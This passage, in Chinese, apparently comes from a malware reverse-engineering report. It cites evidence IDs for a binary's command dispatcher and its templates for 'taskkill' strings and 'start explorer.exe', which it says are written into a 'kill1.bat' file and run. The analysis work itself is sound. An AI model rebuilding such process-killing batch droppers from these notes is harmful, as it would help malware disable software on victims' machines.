  `cmd1` 键引用 `ev_ad05e327abf21c039432e9f3473280050033e0a177bc93d4514cf998da6e2d25`、
  `cmd3` 键引用 `ev_69e4fc7555b77a4830af2f40aaf6be43395df9156d76f3b4eca29e5a5659e975`；
  分派器汇编页 `ev_5b8fbf85eaaa1cfc758079984fa876fea9cd8c6fd10176ce7d6117e22c1fb502`）。
  发送侧模板与拼接证据：`ev_a76b5ab06175c2e2a38d45ec39bf77f52f798f0267211d02f6381e0fdad598bd`
  （`taskkill` 两条字符串）、`ev_e339873372f94483c284392208c4e77b92c1c01d6f3644a1066df2b949555880`
  （`0x589690` 起的长串原文）、`ev_01e83d63c0aa0e9bbd19c82200b66f019b49a5bf3cf9fd6ec0fe08a0336131b8`
  （`start explorer.exe` / `%s`）。

仍**未实测**的部分只剩运行时分支本身：Win7/8 上 `kill1.bat` 真的被执行的效果（托管 runner 是
Win10.0.26100，恒走 `FUN_00439ef0()` 的跳过分支）。这不影响「两串都被原样写入 bat 并执行」的结论。
